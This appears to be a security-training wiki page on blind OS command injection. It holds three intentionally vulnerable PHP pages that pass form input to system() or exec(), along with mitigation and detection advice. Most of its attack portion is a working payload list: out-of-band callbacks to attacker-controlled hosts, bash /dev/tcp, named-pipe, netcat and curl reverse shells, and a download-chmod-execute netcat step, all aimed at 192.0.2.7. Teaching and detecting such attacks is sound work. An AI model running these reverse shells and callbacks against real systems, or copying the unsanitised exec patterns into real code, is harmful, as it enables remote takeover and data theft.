# Blind OS Command Injection Example

## What is Blind OS Command Injection?

Blind OS command injection is a type of command injection vulnerability where an attacker can execute arbitrary commands on the server, but **the output of the commands is not visible** or returned directly in the application's response. This makes detection and exploitation more challenging because the attacker receives no immediate feedback from the injected commands.


## How Blind OS Command Injection Works

- The attacker injects a malicious payload containing OS commands into a vulnerable parameter.
- The application runs the command on the server but does **not** display command output.
- The attacker infers successful injection by side effects such as:
    - **Timing delays** caused by commands like `sleep`
    - **Out-of-band interactions** (OAST), such as making the server perform network requests to attacker-controlled servers
    - Changes in application or file states that the attacker can later verify


### Example Techniques:

- **Time-based detection:** Inject commands that delay response (e.g., `; sleep 5`). If the server responds slower by 5 seconds, the injection succeeded.
- **Out-of-band detection:** Inject commands that cause the server to perform DNS lookups or HTTP requests to attacker-controlled domains, then monitor for these requests externally.


## Sample Blind Command Injection Payloads

```bash
; sleep 10
```

- Introduces a 10-second delay, observable by measuring response time.

```bash
; wget http://attacker.oast.site
```

- Forces the server to make an HTTP request to the attacker zone, signaling successful injection.

```bash
; nslookup attacker.com
```

- Causes a DNS request to a domain controlled by the attacker.


## Why Blind Command Injection Is a Concern

- Attackers don’t get immediate output, but can still execute arbitrary commands.
- Can be used for remote code execution, data exfiltration, or pivoting.
- Often requires creative detection strategies like timing attacks or monitoring network traffic.
- More difficult to detect than typical command injections because there's no direct output.


## Mitigation Summary

- Always validate and sanitize user inputs rigorously.
- Avoid building shell commands with unsanitized input.
- Use escaping libraries like `escapeshellarg()` in PHP.
- Apply principle of least privilege to command execution environments.
- Monitor server behavior for anomalous timing or outgoing connections.


## References

- [PortSwigger: OS command injection](https://portswigger.net/web-security/os-command-injection)
- [OWASP: Command Injection](https://owasp.org/www-community/attacks/Command_Injection)
- [Fastly Blog: OS Command Injection](https://www.fastly.com/learning/application-attacks/what-is-os-command-injection)
- [Beagle Security - Blind OS command injection](https://beaglesecurity.com/blog/vulnerability/blind-os-command-injection-using-timing-attacks.html)


## os-command-injection-blind.php

```bash
vim os-command-injection-blind.php
```

```php
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>OS Command Injection Blind</title>
<style>
    body {
        font-family: Arial, sans-serif;
        background-color: #fafafa;
        color: #333;
        max-width: 700px;
        margin: 40px auto;
        padding: 20px;
        box-shadow: 0 0 12px rgba(0,0,0,0.1);
        border-radius: 8px;
    }
    h1 {
        color: #2f4f4f;
        border-bottom: 3px solid #4caf50;
        padding-bottom: 10px;
        text-align: center;
    }
    form {
        margin-top: 20px;
        text-align: center;
    }
    input[type="text"] {
        padding: 10px;
        font-size: 1rem;
        border-radius: 5px;
        border: 1px solid #ccc;
        width: 60%;
    }
    input[type="submit"] {
        margin-top: 10px;
        padding: 12px 25px;
        font-size: 1rem;
        background-color: #4caf50;
        color: white;
        border: none;
        border-radius: 7px;
        cursor: pointer;
    }
    input[type="submit"]:hover {
        background-color: #45a049;
    }
    pre {
        background-color: #222;
        color: #eee;
        padding: 15px 20px;
        border-radius: 8px;
        font-family: Consolas, monospace;
        font-size: 1rem;
        white-space: pre-wrap;
        margin-top: 20px;
        overflow-x: auto;
    }
</style>
</head>
<body>
<h1>Blind OS Command Injection Example</h1>

<form method="POST" action="os-command-injection-blind.php">
    IP Add: <input type="text" name="ipadd" placeholder="Enter IP address" required><br />
    <input type="submit" name="ping" value="Ping">
</form>

<?php
if (isset($_POST['ipadd'])) {

    $cmd = "ping -c 4 " . $_POST['ipadd'] . " > /dev/null";

    system($cmd);

}
?>

</body>
</html>
```

### Explanation

- This example accepts an IP address input from the user in a form.
- The ping command output is redirected to `/dev/null`, achieving a blind OS command injection scenario.
- Since output is suppressed, users do not see command output but the command still executes on the server.
- If input is invalid, an error message is displayed to prevent injection.
- Input validation and escaping are not performed in this vulnerable version, making it susceptible to injection attacks.


### Security Best Practices

- Always validate user input for expected formats or whitelist values to ensure only safe input is processed.
- Use escaping functions like `escapeshellarg()` when executing shell commands to prevent injection by safely quoting arguments.
- Avoid using shell commands to process user input when possible; prefer native code or APIs that do not invoke the system shell.
- Implement strong input validation (whitelists, type checks) rather than relying on sanitization to prevent injection.
- For blind injections, attackers may infer successful execution through timing delays, side effects, or out-of-band interactions, so monitoring and detection are crucial.
- When shell commands are unavoidable, limit privileges of the execution environment to reduce potential damage.

## os-command-injection-blind-2.php

```bash
vim os-command-injection-blind-2.php
```

```php
<!DOCTYPE html>

<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>OS Command Injection Blind</title>
</head>
<body>

<h1> OS Command Injection Blind </h1>

<form action="os-command-injection-blind-2.php" method="POST">

IP Add:<input type="text" name="ipadd"><br />
<input type="submit" name="ping" value="ping">

</form>

<pre>

<?php

if (isset($_POST['ipadd'])) {

    // Vulnerable code: user input directly concatenated to the shell command without validation or escaping
    $cmd = "ping -c 4 " . $_POST['ipadd'] . " > /dev/null";

    exec($cmd);

}

?>

</pre>

</body>
</html>
```


### Explanation

- This example accepts a user-supplied IP address via a form.
- The command executed is `ping -c 4 <user_input> > /dev/null`.
- The output is discarded (blind injection), so no command output is returned.
- No input validation or shell escaping is performed, so the script is vulnerable to OS command injection.
- Attackers can inject commands through metacharacters like `;`, `&&`, or newline sequences.
- Since output is suppressed, attackers rely on timing, external network callbacks, or error side effects to detect success.


### Security Best Practices (not applied in this code)

- Validate user input strictly using PHP's `filter_var()` with `FILTER_VALIDATE_IP`.
- Escape shell arguments with `escapeshellarg()` to prevent injection.
- Limit or avoid shell command usage with untrusted input.
- Monitor for anomalous behavior indicating injection or exploitation.
- Use least privilege execution environment for commands to reduce impact from attacks.

## os-command-injection-blind-3.php

```bash
vim os-command-injection-blind-3.php
```

```php
<!DOCTYPE html>

<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>OS Command Injection</title>
</head>
<body>

<h1>OS Command Injection</h1>

<form action="os-command-injection-blind-3.php" method="POST">
  <label for="cars">Run OS Command:</label>
  <select name="cmd" id="cmd">
    <option value="date">Date</option>
    <option value="free -h">Free</option>
    <option value="uptime">Uptime</option>
  </select>
  <br><br>
  <input type="submit" name="run" value="run">
</form>

<?php

if (isset($_POST['run'])) {

    $cmd = $_POST['cmd'];

    exec($cmd);

}

?>

</body>
</html>
```

### Explanation

- This PHP application allows the user to select one of three predefined OS commands (`date`, `free -h`, `uptime`) via a dropdown.
- The selected command value is taken from the POST parameter `cmd` and executed with `exec()`.
- Since the dropdown limits the commands, the risk of injection is somewhat reduced.
- However, if an attacker manipulates the POST request directly, arbitrary commands can be sent to the `exec()` function because there is no validation or sanitization.
- This creates a potential blind OS command injection vulnerability, where the output of the command is not directly shown or controlled, but the command runs on the server.

### Security Recommendations

- Always validate and sanitize user input, even from form controls.
- Use a whitelist of allowed commands on the server side, and enforce it before execution.
- Avoid passing raw input to shell commands without checks.
- Consider using `escapeshellarg()` if dynamic arguments are necessary.
- Ideally, avoid using shell commands; use language-native APIs whenever possible.


### Payload

#### Basic command chaining and system info

```bash
8.8.8.8;id;uname
```

- Pings Google DNS (8.8.8.8).
- Runs `id` to reveal current user info.
- Runs `uname` to disclose system kernel info.
- `;` separates commands, enabling chaining.

#### Repetition to confirm injection

```bash
8.8.8.8;id;id
```

- Runs `id` twice to confirm consistent command execution.

#### Internal network reconnaissance

```bash
127.0.0.1; ping -c 2 192.0.2.7
```

- Pings localhost.
- Executes ping to an internal IP, probing internal network connectivity.

#### Out-of-band interaction for detection

```bash
127.0.0.1; wget http://hxisarbga3g9hdmg67i5iqscu30uoxcm.oastify.com
```

- Downloads or triggers a request from the victim to a controlled OAST server.
- Used to verify injection via external callback.

#### Network sniffing utilities (manual commands)

```bash
tcpdump -i eth0 icmp
```

```bash
tcpdump -i eth0 -n icmp
```

```bash
tcpdump -i eth0 udp port 53
```

```bash
tcpdump -i eth0 -n udp port 53
```

- Network traffic monitoring on ICMP and DNS (UDP 53) protocols.
- Useful for intercepting sensitive network data.

#### Delay injection for blind detection

```bash
;sleep 60
```

- Introduces a 60 second delay.
- Time-based technique to confirm command execution silently.

#### Payload hosting/server setup

```bash
python2.7 -m SimpleHTTPServer 80
```

```bash
python -m http.server 80
```

- Hosts a simple HTTP server.
- Useful for hosting malicious payloads for later retrieval.

#### Out-of-band data exfiltration

```bash
; wget http://192.0.2.7
```

```bash
; curl http://192.0.2.7
```

- Forces victim server to make requests to attacker-controlled IP.
- Confirms injection and can be used to exfiltrate data.

#### DNS lookup manipulation

```bash
; nslookup abc123.com 192.0.2.7
```

- Performs DNS query using a custom DNS server.
- Facilitates data exfiltration using DNS queries.


#### Create test file

```bash
touch 123.txt
```

- Creates an empty file named `123.txt` on the system.
- Often used as a marker to prove the attacker gained write access.


#### Write base64 string to file

```bash
echo 'bGFidXNlcg==' > bGFidXNlcg==.txt
```

- Writes the base64-encoded string `bGFidXNlcg==` (which decodes to "labuser") into a file named `bGFidXNlcg==.txt`.
- Used for testing write access or covert data transfer.


#### Bash reverse shell one-liners

```bash
/bin/bash -c 'bash -i >& /dev/tcp/192.0.2.7/443 0>&1'
```

```bash
/bin/bash -c 'sh -i >& /dev/tcp/192.0.2.7/443 0>&1'
```

```bash
bash -i >& /dev/tcp/192.0.2.7/443 0>&1
```

```bash
/bin/bash -i >& /dev/tcp/192.0.2.7/443 0>&1
```

- Opens an interactive shell (`bash` or `sh`) on the victim which connects back to the attacker at IP `192.0.2.7` on port 443.
- Redirects input/output over TCP, allowing remote command execution.


#### Named pipe reverse shell

```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc 192.0.2.7 443 >/tmp/f
```

- Creates a named pipe `/tmp/f`.
- Pipes input/output through the pipe, creating an interactive shell through netcat connection to attacker on port 443.
- Used when direct reverse shells are restricted.


#### Netcat reverse shell

```bash
nc 192.0.2.7 443 -e /bin/bash
```

- Uses netcat (`nc`) to connect to attacker on port 443 and execute `/bin/bash`.
- Simple and effective reverse shell, common in pentesting.


#### Curl-based reverse shell

```bash
C='curl -Ns telnet://192.0.2.7:443'; $C </dev/null 2>&1 | /bin/bash 2>&1 | $C >/dev/null
C='curl -Ns telnet://192.0.2.7:443'; $C </dev/null 2>&1 | /bin/bash | $C >/dev/null
```

- Uses `curl` to initiate a TCP connection in a way similar to telnet.
- Pipes shell input/output through this connection for remote control.
- Bypasses some firewall restrictions that allow HTTP traffic.


#### Download, prepare, and run netcat binary

```bash
wget http://192.0.2.7/nc -O /tmp/nc
```

```bash
ls -lh /tmp/nc
```

```bash
chmod -v 777 /tmp/nc
```

```bash
/tmp/nc -e /bin/bash 192.0.2.7 443
```

- Downloads a custom Netcat binary from the attacker.
- Confirm file presence and permission.
- Grants execution permission.
- Executes it to connect back to attacker for shell.
- Useful if native `nc` is unavailable or restricted.


### Summary

Attackers combine these payloads to:

- Execute system-level commands by chaining payloads.
- Reconfirm access via repeated commands.
- Explore internal network reachability.
- Perform silent out-of-band callbacks for detection.
- Sniff network traffic for sensitive data.
- Use time delays to identify blind injection points.
- Set up infrastructure to host or retrieve payloads.
- Exfiltrate information covertly over HTTP or DNS.


### References for deeper understanding

- [PortSwigger OS Command Injection Guide](https://portswigger.net/web-security/os-command-injection)
- [PayloadsAllTheThings - Command Injection](https://swisskyrepo.github.io/PayloadsAllTheThings/Command%20Injection/)
- [OWASP Command Injection](https://owasp.org/www-community/attacks/Command_Injection)

## Detection

Blind command injection is *harder to exploit* than the visible kind and, for a defender, **no harder to detect** — because the attacker still has to make the web server run a process, and the confirmation techniques they need add a second signature on top.

- **Process lineage — unchanged and still decisive.** Blindness affects only whether the attacker sees output; it does not change what happens on the host. A shell or network tool whose parent is `httpd`, `nginx`, `php-fpm`, `w3wp` or `node` is the attack, visible via auditd, eBPF or Sysmon Event ID 1 regardless of whether anything was echoed back.

- **The confirmation channel is an extra gift.** Because there is no output, the attacker must confirm execution out of band, and both methods are loud:
  - **DNS and HTTP egress from the web tier** — `nslookup`, `curl` or `ping` toward an attacker-controlled domain. A web server resolving an unfamiliar name is high signal; the legitimate egress list is short.
  - **Deliberate delays** — `sleep 10`, `ping -c 10 127.0.0.1`. Response times quantised to round numbers of seconds, on one parameter, from one source.

- **Interaction-server domains.** Burp Collaborator (`oastify.com`), `interact.sh` and equivalents appearing in DNS logs from application infrastructure. Trivially evaded with a private domain, so treat it as a cheap first pass and rely on the "unfamiliar domain" rule underneath it.

- **Output redirection into the web root.** A common blind technique is writing command output to a file under the document root and fetching it. Watch for new files in served directories, and for requests to paths that did not exist minutes earlier — a `404` followed by a `200` for the same novel path is the write-then-read pattern.

- **Reconnaissance commands as web-process children.** `whoami`, `id`, `uname -a`, `cat /etc/passwd` — confirmation of exploitation, not probing.

> [!warning]
> **Egress filtering breaks the technique, not just the alert.** A web tier that cannot make outbound DNS or HTTP requests has no out-of-band confirmation channel, which forces the attacker onto timing alone — slower, noisier, and far easier to spot. It is the single highest-value control for this variant, and every blocked attempt is also a log entry.

---

## Related
- [[OS-Command-Injection]] — parent concept and methodology
- [[OS-Command-Injection-Example]] — non-blind counterpart example
- [[Blind-Command-Injection-Payloads]] — the time-based, out-of-band and file-write payload set this walkthrough uses.
- [[Command-Injection-Payload]] — payload hub and post-execution catalogue.
- [[Command-Injection-Separators]] — choosing the separator before any timing measurement is meaningful.
- [[Command-Injection-Filter-Bypass]] — what to do when `sleep`, `curl` or `nslookup` is the blocked word.
- Remote-Code-Execution-to-Reverse-shell — escalate to an interactive shell
